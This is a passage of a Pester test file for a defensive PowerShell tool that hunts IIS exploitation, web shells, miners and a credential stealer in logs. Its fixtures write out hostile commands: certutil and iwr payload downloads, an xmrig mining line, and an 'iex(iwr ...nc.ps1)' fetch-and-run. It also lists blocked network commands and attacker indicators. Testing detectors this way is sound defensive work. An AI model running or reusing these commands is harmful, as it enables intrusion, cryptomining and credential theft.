        $row = [pscustomobject]@{ Severity = 'High'; Check = 'c'; Detail = 'd'; EvidenceType = 'Context'; Confidence = 'Low'; RuleId = 'NEM-AD-001'; TimestampUTC = ''; SourceFile = ''; SourceLineNumber = ''; SourceIP = ''; HttpMethod = ''; HttpStatus = ''; MatchedIndicators = ''; CorrelationId = ''; RecommendedAction = ''; Host = 'H'; Tool = 'T' }
        $names = @((Get-ReportRows @($row) $true)[0].PSObject.Properties.Name)
        $names[0..7] | Should -Be @('Severity', 'Check', 'Detail', 'Host', 'Tool', 'EvidenceType', 'Confidence', 'RuleId')
    }
    It 'redacts a harvested secret in an exported command line' {
        $row = [pscustomobject]@{ Severity = 'High'; Check = 'Harvest: Stored secrets search'; Detail = 'findstr /si password web.config -> password=Winter2026!'; EvidenceType = 'PotentialDataExfiltration'; Confidence = 'Moderate'; RuleId = ''; TimestampUTC = ''; SourceFile = ''; SourceLineNumber = ''; SourceIP = ''; HttpMethod = ''; HttpStatus = ''; MatchedIndicators = ''; CorrelationId = ''; RecommendedAction = ''; Host = 'H'; Tool = 'T' }
        (Get-ReportRows @($row) $true)[0].Detail | Should -Not -Match 'Winter2026'
    }
}

Describe 'Safety: read-only, offline, bounded regexes' {
    BeforeAll {
        $tokens = $null; $errors = $null
        $script:Ast = [System.Management.Automation.Language.Parser]::ParseInput($Source, [ref]$tokens, [ref]$errors)
        $script:Commands = @($Ast.FindAll({ param($n) $n -is [System.Management.Automation.Language.CommandAst] }, $true))
        $script:CommandNames = @($Commands | ForEach-Object { $_.GetCommandName() } | Where-Object { $_ } | Sort-Object -Unique)
    }
    It 'calls no network command' {
        foreach ($c in 'Invoke-WebRequest', 'Invoke-RestMethod', 'iwr', 'irm', 'curl', 'wget', 'Test-NetConnection', 'Test-Connection', 'Resolve-DnsName', 'Start-BitsTransfer', 'Send-MailMessage', 'Invoke-Command', 'New-PSSession', 'Enter-PSSession') {
            $CommandNames | Should -Not -Contain $c
        }
    }
    It 'creates no network client type' {
        $types = @($Ast.FindAll({ param($n) $n -is [System.Management.Automation.Language.TypeExpressionAst] -or $n -is [System.Management.Automation.Language.TypeConstraintAst] }, $true) | ForEach-Object { $_.TypeName.FullName })
        $types += @($Commands | Where-Object { $_.GetCommandName() -eq 'New-Object' } | ForEach-Object { $_.CommandElements[1].Extent.Text })
        foreach ($t in $types) { $t | Should -Not -Match '^(System\.)?Net\.(WebClient|Sockets|Http|WebRequest|HttpWebRequest|Dns)' }
    }
    It 'calls no command that changes the host' {
        foreach ($c in 'Set-ItemProperty', 'New-ItemProperty', 'Remove-Item', 'Remove-ItemProperty', 'Rename-Item', 'Move-Item', 'Copy-Item', 'Clear-Content', 'Stop-Process', 'Stop-Service', 'Set-Service', 'Restart-Service', 'Set-MpPreference', 'Add-MpPreference', 'Register-ScheduledTask', 'Unregister-ScheduledTask', 'Disable-ScheduledTask', 'New-LocalUser', 'Set-Acl', 'Start-Process', 'Invoke-Expression', 'iex', 'Add-Content', 'Out-File') {
            $CommandNames | Should -Not -Contain $c
        }
    }
    It 'writes only into the output folder' {
        foreach ($c in @($Commands | Where-Object { $_.GetCommandName() -in 'New-Item', 'Set-Content', 'Export-Csv' })) {
            $c.Extent.Text | Should -Match '\$OutDir|\$csv|\$jsonPath'
        }
    }
    It 'finishes <Name> on hostile input quickly' -ForEach @(
        @{ Name = 'AD markers';   Rx = { $AdMarkerRx };     In = { '~~' + ('D' * 100000) } }
        @{ Name = 'ARTEX marker'; Rx = { $ArtexMarkerRx };  In = { 'artex-' + ('9' * 100000) + 'x' } }
        @{ Name = 'RAT markers';  Rx = { $RatMarkerRx };    In = { ('x-bot-' * 30000) } }
        @{ Name = 'Vault search'; Rx = { $Harvest['Secret store search (Vault)'] }; In = { 'findstr ' + (' ' * 100000) + 'x' } }
        @{ Name = 'Share access'; Rx = { $Harvest['Domain share access'] };         In = { '\\' + ('a' * 100000) } }
        @{ Name = 'Domain discovery'; Rx = { $Harvest['Domain discovery'] };        In = { 'whoami /groups' + (' a' * 50000) } }
    ) {
        $rx = [regex]::new((& $Rx), 'IgnoreCase', [timespan]::FromSeconds(2))
        { [void]$rx.IsMatch((& $In)) } | Should -Not -Throw
    }
    # A 4688 command line can hold 32,767 characters. A pattern word repeated to that length gives every unbounded
    # ".*" a new start position, which made several patterns take seconds to minutes per event.
    It 'finishes every command pattern on a 32 KB command line made of one repeated word' {
        $words = 'dir ', 'where ', 'type ', 'copy ', 'findstr /si ', 'net user ', 'curl ', 'Invoke-WebRequest ', 'reg save ', 'comsvcs ', 'certutil ', 'appcmd list config ', 'sls '
        $patterns = @{ CmdRegex = $CmdRegex; MachineKeyRx = $MachineKeyRx }
        foreach ($k in $Harvest.Keys) { $patterns["Harvest: $k"] = $Harvest[$k] }
        $slow = foreach ($p in $patterns.Keys) {
            $rx = [regex]::new($patterns[$p], 'IgnoreCase', [timespan]::FromSeconds(2))
            foreach ($w in $words) {
                $in = $w * [math]::Floor(32000 / $w.Length)
                try { [void]$rx.IsMatch($in) } catch [System.Text.RegularExpressions.RegexMatchTimeoutException] { "$p on '$w'" }
            }
        }
        @($slow) | Should -BeNullOrEmpty
    }
}

Describe 'End-to-end run in offline mode' -Skip:($env:OS -ne 'Windows_NT') {
    BeforeAll {
        $script:PsExe = (Get-Process -Id $PID).Path
        $script:E2eHdr = '#Fields: date time c-ip cs-method cs-uri-stem cs-uri-query cs(User-Agent) sc-status sc-bytes'
        # Runs the real script in a child process over a folder holding one log file; -Lock keeps that file unreadable meanwhile.
        function Invoke-Hunt([string[]]$Lines, [switch]$Lock) {
            $id = [guid]::NewGuid().ToString('N')
            $logs = Join-Path $TestDrive "e2e-logs-$id"; $out = Join-Path $TestDrive "e2e-out-$id"
            New-Item -ItemType Directory -Path $logs | Out-Null
            $log = Join-Path $logs 'u_ex261209.log'
            [System.IO.File]::WriteAllLines($log, [string[]]$Lines)
            $hold = $null
            if ($Lock) { $hold = [IO.FileStream]::new($log, [IO.FileMode]::Open, [IO.FileAccess]::ReadWrite, [IO.FileShare]::None) }
            try {
                & $PsExe -NoProfile -ExecutionPolicy Bypass -File $ScriptPath -LogPath $logs -OnlyIisLogs -ExitCode -OutDir $out -Since '2026-12-01' | Out-Null
                $code = $LASTEXITCODE
            } finally { if ($hold) { $hold.Dispose() } }
            $csv = @(Get-ChildItem -LiteralPath $out -Filter *.csv)
            [pscustomobject]@{ Code = $code; Rows = @(Import-Csv -LiteralPath $csv[0].FullName) }
        }
    }

    It 'reports a calculated-output probe as High and exits 2' {
        $r = Invoke-Hunt @($E2eHdr, '2026-12-09 10:05:00 203.0.113.9 GET /x.aspx p=Response.Write(12345678-1) curl 200 10')
        $r.Code | Should -Be 2
        $hit = @($r.Rows | Where-Object { $_.RuleId -eq 'NEM-HTTP-003' })
        $hit.Count       | Should -Be 1
        $hit[0].Severity | Should -Be 'High'
        $hit[0].SourceIP | Should -Be '203.0.113.9'
    }
    It 'exits 3 on clean logs, because the host itself was not inspected' {
        $r = Invoke-Hunt @($E2eHdr, '2026-12-09 10:00:01 192.0.2.10 GET /index.html - Mozilla 200 300')
        $r.Code | Should -Be 3
        @($r.Rows | Where-Object { $_.Severity -ne 'Info' }).Count | Should -Be 0
    }
    It 'records a log file it could not open as a coverage gap' {
        $r = Invoke-Hunt @($E2eHdr, '2026-12-09 10:00:01 192.0.2.10 GET /index.html - Mozilla 200 300') -Lock
        $gap = @($r.Rows | Where-Object { $_.Check -like 'Coverage:*' -and $_.Detail -match 'Read failed' -and $_.Detail -match 'u_ex261209\.log' })
        $gap.Count | Should -Be 1
        $gap[0].EvidenceType | Should -Be 'CoverageGap'
    }
}


Describe 'Version' {
    It 'uses one version number in the script and the changelog' {
        $Source -match '(?m)^\$ScriptVersion = ''(\d+\.\d+\.\d+)''' | Should -BeTrue
        $v = [regex]::Escape($Matches[1])
        $Source | Should -Match "Version:\s+$v"
        $Source | Should -Not -Match 'Hunt v\d+\.\d+\.\d+'   # the banner prints the variable, not a second literal
        (Get-Content -LiteralPath (Join-Path $PSScriptRoot '..\CHANGELOG.md') -Raw) | Should -Match "(?m)^## \[$v\]"
    }
}

Describe 'HoneyLabs honeypot report' {
    BeforeAll {
        function Rec([string]$Ua) { [pscustomobject]@{ UriStem = '/'; UriQuery = ''; UserAgent = $Ua; HttpStatus = '200' } }
        function New-HdrLog([string]$Field, [string]$Value) {
            $p = Join-Path $TestDrive ([guid]::NewGuid().ToString('N') + '.log')
            [IO.File]::WriteAllLines($p, [string[]]@("#Fields: date time c-ip cs-method cs-uri-stem cs-uri-query sc-status $Field", "2026-12-11 09:00:00 198.51.100.9 GET /index.html - 200 $Value"))
            Get-Item -LiteralPath $p
        }
    }
    BeforeEach { $script:Captured.Clear() }

    It 'carries the payload, C2 and exploit-sender IPs HoneyLabs saw' {
        foreach ($ip in '45.67.86.85', '77.239.124.139', '23.148.180.192', '217.154.63.180', '87.83.64.13', '38.60.125.177', '180.210.220.54', '167.71.76.59', '85.155.15.124', '35.241.105.140') { $IocIPs | Should -Contain $ip }
    }
    It 'carries the dropper, file-host and mining-pool domains' {
        foreach ($d in 'aic2.fuckapt.com', 'files.catbox.moe', 'mine.c3pool.com', 'pool.supportxmr.com') { $IocDomains | Should -Contain $d }
    }
    It 'carries the XMRig and HTTP-module hashes' {
        $IocHashes.ContainsKey('0736c6871a9076b9efedb334fb7786aa34cb0d598667703e3fe680c21e30b925') | Should -BeTrue
        $IocHashes.ContainsKey('ad90a97ca1a0e3dbd12fb7ef43447904982168fc577dbc08fa466fabe97cfe17') | Should -BeTrue
    }
    It 'rates <Text> as <Sev> / <Conf>' -ForEach @(
        @{ Text = 'w3wp.exe -> 167.71.76.59:443'; Sev = 'Medium'; Conf = 'Low' }
        @{ Text = 'dns files.catbox.moe'; Sev = 'Medium'; Conf = 'Low' }
        @{ Text = 'w3wp.exe -> 45.67.86.85:80'; Sev = 'High'; Conf = 'Moderate' }
        @{ Text = 'dns aic2.fuckapt.com'; Sev = 'High'; Conf = 'Moderate' }
        @{ Text = 'svchost.exe -> mine.c3pool.com:443'; Sev = 'High'; Conf = 'Moderate' }
    ) {
        $r = Get-NetIocRating $Text
        $r.Severity | Should -Be $Sev
        $r.Confidence | Should -Be $Conf
    }
    It 'NEM-HTTP-007 flags the tool User-Agent <Ua>' -ForEach @(
        @{ Ua = 'nemesiis-go' }, @{ Ua = 'nemesiis-go/1.0' }, @{ Ua = 'nemesiis-cve-2026-142748-poc' }, @{ Ua = 'nemesiis-9619' }
        @{ Ua = 'Sploitus.agency/1.0' }, @{ Ua = 'NemesIIS-Killworld-Go/1.0' }, @{ Ua = 'Nemesis-Killworld-Go' }
    ) {
        @((Invoke-NemRules (Rec $Ua)).RuleId) | Should -Contain 'NEM-HTTP-007'
    }
    It 'NEM-HTTP-007 stays quiet for <Ua>' -ForEach @(
        @{ Ua = 'NemesisBrowser/2.0' }, @{ Ua = 'Mozilla/5.0+(Windows+NT+10.0;+Win64;+x64)+AppleWebKit/537.36' }
    ) {
        @((Invoke-NemRules (Rec $Ua)).RuleId) | Should -Not -Contain 'NEM-HTTP-007'
    }
    It 'NEM-HTTP-008 reports a logged <Field> header' -ForEach @(
        @{ Field = 'X-C' }, @{ Field = 'cs(X-C)' }, @{ Field = 'X-F' }, @{ Field = 'cs(X-F)' }, @{ Field = 'X-S' }, @{ Field = 'cs(X-S)' }
        @{ Field = 'X-Implant-Token' }, @{ Field = 'cs(X-Implant-Token)' }, @{ Field = 'X-NemesIIS' }, @{ Field = 'sc(X-NemesIIS)' }
    ) {
        [void](Invoke-IisLogScan -Files @(New-HdrLog $Field 'k7d2x') -Since ([datetime]'2026-12-01') -Staged @())
        @($Captured | Where-Object RuleId -eq 'NEM-HTTP-008').Count | Should -Be 1
    }
    It 'NEM-HTTP-008 leaves X-Token alone: applications use that name for their own tokens' {
        [void](Invoke-IisLogScan -Files @(New-HdrLog 'cs(X-Token)' 'abc') -Since ([datetime]'2026-12-01') -Staged @())
        @($Captured | Where-Object RuleId -eq 'NEM-HTTP-008').Count | Should -Be 0
    }
    It 'names <Name> as a suspicious temp file: <Hit>' -ForEach @(
        @{ Name = 'client_console.exe'; Hit = $true }, @{ Name = 'PotatoRun.exe'; Hit = $true }, @{ Name = 'PotatoRun.exe.b64'; Hit = $true }
        @{ Name = 'nem_probe.txt'; Hit = $true }, @{ Name = 'nn.txt'; Hit = $true }, @{ Name = 'nms659634.txt'; Hit = $true }
        @{ Name = 'WebGrease.Ext.dll'; Hit = $true }, @{ Name = 'WebGrease.dll'; Hit = $false }, @{ Name = 'nnn.txt'; Hit = $false }
        @{ Name = 'nms12.txt'; Hit = $false }, @{ Name = 'client_console2.exe'; Hit = $false }
    ) {
        $Name -match $TempNameRegex | Should -Be $Hit
    }
    It 'finds the command marker in <Cmd>' -ForEach @(
        @{ Cmd = 'cmd /c echo NMS-a02aad786726,%COMPUTERNAME%,%USERNAME%,%PROCESSOR_ARCHITECTURE%' }
        @{ Cmd = 'cmd /c echo RCEM:[%COMPUTERNAME%] & ver' }
        @{ Cmd = 'cmd /c whoami > %TEMP%\nms659634.txt 2>&1' }
        @{ Cmd = 'cmd /c del /f /q "C:\Windows\TEMP\nem_probe.txt"' }
        @{ Cmd = 'powershell -c "iwr http://203.0.113.5/client_console.exe -OutFile C:\windows\temp\client_console.exe"' }
        @{ Cmd = 'cmd /c certutil -urlcache -split -f http://203.0.113.5:8099/WebGrease.Ext.dll C:\inetpub\wwwroot\bin\WebGrease.Ext.dll' }
        @{ Cmd = 'xmrig.exe -o 203.0.113.5:443 -u 88Qy822SRP82GzmPnGFga8D3sCKm4JkZnFAst46UEeaDaWDhdxQA8mp3G2Z3J2AU5yZmuPR6o4reBDDc2XghR6SASRve2s9 --tls' }
    ) {
        Test-CmdIoc $Cmd | Should -BeTrue
    }
    It 'sees certutil through quotes or carets cmd strips: <Cmd>' -ForEach @(
        @{ Cmd = 'cmd /c (c"e""r""t""u""t""i""l" -"u""r""l""c""a""c""h""e" -split -f http://203.0.113.5/a.exe C:\Windows\Temp\a.exe)' }
        @{ Cmd = 'cmd /c c^e^r^t^u^t^i^l -urlcache -f http://203.0.113.5/a.exe a.exe' }
    ) {
        Test-CmdIoc $Cmd | Should -BeTrue
    }
    It 'leaves ordinary commands alone: <Cmd>' -ForEach @(
        @{ Cmd = 'cmd /c echo NMS-config done' }, @{ Cmd = 'cmd /c type C:\data\nn.txt' }, @{ Cmd = 'cmd /c echo "RCEM" report' }
    ) {
        Test-CmdIoc $Cmd | Should -BeFalse
    }
    It 'counts any potato tool as privilege escalation: <Cmd> is <Hit>' -ForEach @(
        @{ Cmd = 'certutil -f -decode "C:\Windows\TEMP\PotatoRun.exe.b64" "C:\Windows\TEMP\PotatoRun.exe"'; Hit = $true }
        @{ Cmd = 'C:\Windows\TEMP\PotatoRun.exe -cmd "whoami"'; Hit = $true }
        @{ Cmd = 'notepad C:\recipes\potato.docx'; Hit = $false }
    ) {
        $Cmd -match $Harvest['Privilege escalation tools'] | Should -Be $Hit
    }
    It 'finds exploit code in a compiled file: <Text>' -ForEach @(
        @{ Text = 'Response.Write("NEMESIIS-R" & "CE:" & Environment.MachineName)' }
        @{ Text = 'Response.Write("SPLOITUS-RCE:" & tok)' }
        @{ Text = 'GetType("System.AppContextSwitches").GetField("_useLegacyPathHandling", flags).SetValue(Nothing, -1)' }
    ) {
        Test-PocBytes ([Text.Encoding]::ASCII.GetBytes($Text)) | Should -BeTrue
    }
    It 'reports AppContextSwitches reflection in a logged URL' {
        $line = '2026-12-11 10:49:00 10.0.0.5 GET /x/System.AppContextSwitches/_useLegacyPathHandling/default.aspx - 80 - 87.98.227.134 - 500 0 0 15'
        $line | Should -Match $LogPatterns['VB source in the URL'].Rx
    }
    It 'reports a command in the c parameter: <Line> is <Hit>' -ForEach @(
        @{ Line = '2026-12-11 11:04:00 10.0.0.5 GET /x/default.aspx c=whoami+>+%25TEMP%25nms659634.txt+2>&1 80 - 87.83.64.13 - 500 0 0 15'; Hit = $true }
        @{ Line = '2026-12-11 11:04:00 10.0.0.5 GET /x/default.aspx a=1&c=cmd+/c+ipconfig 80 - 203.0.113.5 - 200 0 0 15'; Hit = $true }
        @{ Line = '2026-12-11 11:04:00 10.0.0.5 GET /shop/list.aspx c=network&p=2 80 - 203.0.113.5 - 200 0 0 15'; Hit = $false }
        @{ Line = '2026-12-11 11:04:00 10.0.0.5 GET /a.aspx abc=whoami 80 - 203.0.113.5 - 200 0 0 15'; Hit = $false }
    ) {
        $LogPatterns['Command in parameter c'] | Should -Not -BeNullOrEmpty
        $Line -match $LogPatterns['Command in parameter c'].Rx | Should -Be $Hit
        $LogPatterns['Command in parameter c'].Sev | Should -Be 'Medium'
    }
    It 'treats U+0085 (a Visual Basic line end) like the other line separators: <Case>' -ForEach @(
        @{ Case = 'UTF-8 encoded'; Path = '/x%C2%85y.aspx' }
        @{ Case = '%u encoded'; Path = '/x%u0085y.aspx' }
        @{ Case = 'decoded'; Path = ('/x' + [char]0x85 + 'y.aspx') }
        @{ Case = '%u encoded U+2028'; Path = '/x%u2028y.aspx' }
    ) {
        "2026-12-11 10:00:00 10.0.0.5 GET $Path - 80" | Should -Match $QuoteRx
    }
    It 'does not read a lone %85 (an ellipsis in Windows-1252) as a line separator' {
        '2026-12-11 10:00:00 10.0.0.5 GET /a%85b.aspx - 80' | Should -Not -Match $QuoteRx
    }
    It 'sets HasUnicodeLineSep for an encoded U+0085' {
        (Get-UrlFeatures '/a%C2%85b' '').HasUnicodeLineSep | Should -BeTrue
    }
    It 'counts ..%20/ (a space before the slash) as traversal' {
        (Get-UrlFeatures '/x/..%20/default.aspx' '').HasTraversal | Should -BeTrue
        (Get-UrlFeatures '/a/b..c/d' '').HasTraversal | Should -BeFalse
    }
    It 'recognises the ASP.NET traversal exception (Application 1309): <Hit>' -ForEach @(
        @{ Msg = "Event code: 3005`r`nException message: Cannot use a leading .. to exit above the top directory.`r`nUser host address: 203.0.113.5"; Hit = $true }
        @{ Msg = "Event code: 3005`r`nException message: Object reference not set to an instance of an object."; Hit = $false }
    ) {
        Test-LeadingDotDotError $Msg | Should -Be $Hit
    }
}

Describe 'Hudson Rock: web shell from an exposed operator workspace (NEM-SHELL-001)' {
    # The shell answers with identity=, domain=, user=, machine=, ..., x64proc=, x64os= (Hudson Rock, 2026-12-12).
    It 'finds the reply fields in <Case>' -ForEach @(
        @{ Case = 'ASCII source'; Bytes = [Text.Encoding]::ASCII.GetBytes('Response.Write("identity=" + id + "&proc=w3wp:" + pid + "&x64proc=" + p + "&x64os=" + o)') }
        @{ Case = 'UTF-16 strings in a compiled DLL'; Bytes = [Text.Encoding]::Unicode.GetBytes('x64proc=|x64os=') }
        @{ Case = 'UTF-16 at an odd offset'; Bytes = (@([byte]0) + [Text.Encoding]::Unicode.GetBytes('x64os= ... x64proc=')) }
    ) {
        Test-IdentityShell $Bytes | Should -BeTrue
    }
    It 'needs both fields: <Case>' -ForEach @(
        @{ Case = 'x64proc= alone'; Text = 'var s = "x64proc=" + p;' }
        @{ Case = 'x64os= alone'; Text = 'var s = "x64os=" + o;' }
        @{ Case = 'no equals signs'; Text = 'Environment.Is64BitProcess x64proc x64os' }
        @{ Case = 'an ordinary page'; Text = '<%@ Page Language="C#" %><html><body>Hello</body></html>' }
    ) {
        Test-IdentityShell ([Text.Encoding]::ASCII.GetBytes($Text)) | Should -BeFalse
    }
}

Describe '2.2.2 quick fixes' {
    Context 'Rapid7 corrected one of its IPs on 2026-12-11' {
        It 'matches 67.220.72.79 and no longer the mistyped 67.220.7.79' {
            $IocIPs | Should -Contain '67.220.72.79'
            $IocIPs | Should -Not -Contain '67.220.7.79'
        }
        It 'carries the corrected value in the catalogue' {
            $cat = @((ConvertFrom-Json ([IO.File]::ReadAllText((Join-Path (Split-Path $PSScriptRoot -Parent) 'data\indicators.json')))) | ForEach-Object { $_ })
            @($cat | Where-Object value -eq '67.220.72.79' | Where-Object source_name -eq 'Rapid7').Count | Should -Be 1
            @($cat | Where-Object value -eq '67.220.7.79').Count | Should -Be 0
        }
    }

    Context 'Unicode quotes and separators as %u forms and as mojibake (OffSeq: "IIS can write mojibake")' {
        BeforeAll {
            # UTF-8 bytes read as Windows-1252: the garbled form a pipeline can leave in a log.
            function Get-Mojibake([int]$CodePoint) { [Text.Encoding]::GetEncoding(1252).GetString([Text.Encoding]::UTF8.GetBytes([string][char]$CodePoint)) }
        }
        It 'sees a %u-encoded <Name> in the decoded features' -ForEach @(
            @{ Name = 'left quote';     Stem = '/a%u201cb.aspx'; Prop = 'HasUnicodeQuote' }
            @{ Name = 'right quote';    Stem = '/a%u201Db.aspx'; Prop = 'HasUnicodeQuote' }
            @{ Name = 'fullwidth quote'; Stem = '/a%uff02b.aspx'; Prop = 'HasUnicodeQuote' }
            @{ Name = 'line separator'; Stem = '/a%u2028b.aspx'; Prop = 'HasUnicodeLineSep' }
            @{ Name = 'next line';      Stem = '/a%u0085b.aspx'; Prop = 'HasUnicodeLineSep' }
        ) {
            (Get-UrlFeatures $Stem '').$Prop | Should -BeTrue
        }
        It 'matches mojibake of U+<Hex> in the URL path' -ForEach @(
            @{ Hex = '201C'; Prop = 'HasUnicodeQuote' }
            @{ Hex = '201D'; Prop = 'HasUnicodeQuote' }
            @{ Hex = 'FF02'; Prop = 'HasUnicodeQuote' }
            @{ Hex = '2028'; Prop = 'HasUnicodeLineSep' }
            @{ Hex = '2029'; Prop = 'HasUnicodeLineSep' }
            @{ Hex = '0085'; Prop = 'HasUnicodeLineSep' }
        ) {
            $m = Get-Mojibake ([Convert]::ToInt32($Hex, 16))
            "2026-12-12 10:00:00 10.0.0.5 GET /a${m}b.aspx - 80" | Should -Match $QuoteRx
            (Get-UrlFeatures "/a${m}b.aspx" '').$Prop | Should -BeTrue
        }
        # Not the en dash: its garbled form ends in Windows-1252 0x93, which is a real U+201C and stays a match on purpose.
        It 'ignores mojibake of ordinary punctuation (apostrophe, ellipsis)' {
            foreach ($cp in 0x2019, 0x2026) {
                $m = Get-Mojibake $cp
                "2026-12-12 10:00:00 10.0.0.5 GET /a${m}b.aspx - 80" | Should -Not -Match $QuoteRx
                $f = Get-UrlFeatures "/a${m}b.aspx" ''
                $f.HasUnicodeQuote   | Should -BeFalse
                $f.HasUnicodeLineSep | Should -BeFalse
            }
        }
        It 'leaves mojibake quotes in the query string to the behavioural rules' {
            $m = Get-Mojibake 0x201C
            "2026-12-12 10:00:00 10.0.0.5 GET /search.aspx q=${m}x - 80" | Should -Not -Match $QuoteRx
        }
    }

    Context 'Microsoft Defender threat names (NEM-AV-001)' {
        It 'rates <Name> as <Sev>' -ForEach @(
            @{ Name = 'Exploit:Script/IISNemes.A!gen';            Sev = 'High';   Label = 'CVE-2026-142748' }
            @{ Name = 'Exploit:Script/IISNemes.BD';               Sev = 'High';   Label = 'CVE-2026-142748' }
            @{ Name = 'Behavior:Win32/SuspSharePointInstance.G';  Sev = 'High';   Label = 'CVE-2026-142748' }
            @{ Name = 'Behavior:Win32/SharePointLoadShell.G';     Sev = 'High';   Label = 'CVE-2026-142748' }
            @{ Name = 'Exploit:Win32/IISMemLeak.BT';              Sev = 'Medium'; Label = 'CVE-2026-105519' }
            @{ Name = 'Exploit:Script/IISLeak.A';                 Sev = 'Medium'; Label = 'CVE-2026-105519' }
            @{ Name = 'Backdoor:MSIL/SuspIISModule.G!gen';        Sev = 'High';   Label = 'IIS module' }
            @{ Name = 'Backdoor:MSIL/OWAStealer.B';               Sev = 'High';   Label = 'IIS module' }
            @{ Name = 'Behavior:Win32/SuspGacInstall.B';          Sev = 'High';   Label = 'IIS module' }
            @{ Name = 'Backdoor:MSIL/GodZillaMod.A';              Sev = 'High';   Label = 'web shell' }
            @{ Name = 'Trojan:Win32/WebShellTerminal';            Sev = 'High';   Label = 'web shell' }
            @{ Name = 'Backdoor:MSIL/Godzela';                    Sev = 'High';   Label = 'web shell' }
        ) {
            $r = Get-DefenderNameRating $Name
            $r.Sev   | Should -Be $Sev
            $r.Label | Should -Match ([regex]::Escape($Label))
        }
        It 'keeps other names Medium without a label: <Name>' -ForEach @(
            @{ Name = 'Trojan:Win32/Wacatac.B!ml' }
            @{ Name = 'Backdoor:MSIL/GodzelaX' }
            @{ Name = '' }
        ) {
            $r = Get-DefenderNameRating $Name
            $r.Sev   | Should -Be 'Medium'
            $r.Label | Should -BeNullOrEmpty
        }
    }
}

Describe '2.3.0 vendor batch: Elastic, Lupovis, Acronis TRU, Cynet, Kaseya' {
    Context '#5 first-hand network indicators and hashes' {
        It 'lists the new IPs' {
            foreach ($ip in '186.240.199.73', '69.48.229.90', '149.104.111.81', '179.43.140.215', '172.245.80.44', '141.95.72.59', '15.235.234.199', '38.76.210.37') {
                $IocIPs | Should -Contain $ip
            }
        }
        It 'lists the new hosts by exact name' {
            foreach ($d in 'openclowrestui.com', 'localaiphotoshop.com', 'near-copper-alligator.myfilebase.com', 'docushare.b-cdn.net', 'greedycat.oss-cn-hongkong.aliyuncs.com', 'downlsrv.com') {
                $IocDomains | Should -Contain $d
            }
        }
        It 'lists the new SHA-256 hashes' {
            foreach ($h in '42f6ad2519861fa5a4b95ec8bebc6f37c600c6f68acccb1410e0becf990603c7', '874821f875cd379afcc8a041aeae03233b1ca38e70ce813f1695253ba9ba3235',
                'd5046cdc58e9defb778d7c2eda85fcabf03d50dfd8f9cefb3b1f5b03fe1718ec', 'd68da6f6700869d5bae41a9df9eb88ae2c6d58fa3ca57f527e7d3ee9e8f83bc8',
                '2f87b0754e7e7dae88e753e29a890d65f0c3edcb6fe688fc97fd8237afb71495', '69c51deecd92d7b1be6436d8fd81c49a6e6a6e4298210cf1dd13331647eb63b1',
                '359da271d6edf327c626a7048780f8eaa30f4df0564da5d905686b8b4afe4d64', '9f43186ff13c5ff299c1b52b7ba1bfb82f7a48c7cd9620c9d66a58b99a565363',
                '10c58333f032cb49dc5762472184b66505cc975b1897056dd27f07eb2d294b2c', 'f93c03e96ae19053fd74d169acc4785889d361942afb0dea11de94ae26872476',
                '87c3415fb09ef45b154ec20a18abdb8a7ee1918ae83f0c9670f5040355bc6429', '2ce7cee27db44244b8c782f6873eecf1027600c5862946ef93a8243f15abd527',
                '257d7f44fca6e5b99af399ad4640d3f6eabcbcd3313cafde6ea5bc5d4daf2d90', '78fad8d511290c6a6dfdb94d15e3d7e558b4eeaaf3ad373c4df2d9cb8ae3f9a5',
                'c1a5c7c09fd05faa94973c9015c195a629c05c9525621826978274c9c210ad0c', 'd9fff802b2390e45d803a770a2264a0544945ada52fd0203ef5d55c4ef39a0bc',
                '54d64779b155cfc8a972ce4ffa35174e48790ada4f862a39aaef402e3b917009', 'f7ad94dd80c54168eb486024dd143143543c0e930e4d6789d37b49c3d4088579',
                '70845295fef0c8939d1e3ee5700558f5a941b4fb680a1b899063cb0a26904f64', 'f83560719a0054cb9911811372d0fcb2d8b3704d30c5503cd0aeeccda3dc6b4b',
                'd2fcf28897ddc2137141d838b734664ff7592e03fcd467a433a51cb4976b4fb1', '27b17a1ebe7ce651ece0cb3a4992c8e696e0d83703613adb97f9b1446bd65768') {
                $IocHashes.ContainsKey($h) | Should -BeTrue
            }
        }
        It 'leaves out public tools, a possibly legitimate driver, a public pool and a likely compromised site' {
            foreach ($h in 'b42cb4f7c7f085403e2e4fa58df1f5e781807bc13021ea982ba0ecea3e97352f', '0f56c703e9b7ddeb90646927bac05a5c6d95308c8e13b88e5d4f4b572423e036',
                '94795fd89366e01bd6ce6471ff27c3782e2e16377a848426cf0b2e6baee9449b', '5ab36c116767eaae53a466fbc2dae7cfd608ed77721f65e83312037fbd57c946') {
                $IocHashes.ContainsKey($h) | Should -BeFalse
            }
            $IocDomains | Should -Not -Contain 'xmr-eu1.nanopool.org'
            $IocDomains | Should -Not -Contain 'foxxdentalpbx.mtechli.com'
        }
    }

    Context '#6 nms / nc.ps1 cloud-credential stealer (Sophos, Acronis TRU, Kaseya)' {
        It 'rates the relay hosts High by exact name' {
            foreach ($u in 'iex((iwr -usebasicparsing https://relay.coral-86.eu.org/nc.ps1).content)', 'https://nemesis-relay.coral-86-2.workers.dev/nc.ps1', 'https://nemesis-relay.infraestrutura-dab.workers.dev/nc.ps1') {
                $u | Should -Match $DomainRegex
                (Get-NetIocRating $u).Severity | Should -Be 'High'
            }
        }
        It 'never lists a shared parent domain' {
            foreach ($d in 'workers.dev', 'eu.org', 'myfilebase.com', 'b-cdn.net', 'aliyuncs.com') { $IocDomains | Should -Not -Contain $d }
            'https://some-app.workers.dev/index.js' | Should -Not -Match $DomainRegex
        }
        It 'finds the stealer in <Text>' -ForEach @(
            @{ Text = 'powershell -ep bypass -File C:\Windows\Temp\nemesis_collect.ps1' }
            @{ Text = 'type %TEMP%\nemesis_part_03.txt' }
            @{ Text = '$env:NEM_C2 = "https://x"' }
            @{ Text = 'echo nms-6f2a91c4' }
            @{ Text = 'rundll32 C:\Windows\Temp\ps_7194d050.dat,PsRun' }
        ) {
            Test-CmdIoc $Text | Should -BeTrue
        }
        It 'knows the stealer files in Temp: <Name>' -ForEach @(
            @{ Name = 'nemesis_part_03.txt' }; @{ Name = 'nemesis_collect.ps1' }; @{ Name = 'ps_7194d050.dat' }
        ) {
            $Name | Should -Match $TempNameRegex
        }
    }

    Context '#7 names, paths and markers' {
        It 'rates scheduled task <Name> as <Sev>' -ForEach @(
            @{ Name = 'WinHostUpdate'; Sev = 'High' }; @{ Name = 'WinHostBoot'; Sev = 'High' }
            @{ Name = 'ZV7HqjIjz5'; Sev = 'High' };    @{ Name = 'ZV7HqjIjz5Svc'; Sev = 'High' }
            @{ Name = 'npp_1773'; Sev = 'High' };      @{ Name = 'npp_1773m'; Sev = 'High' }
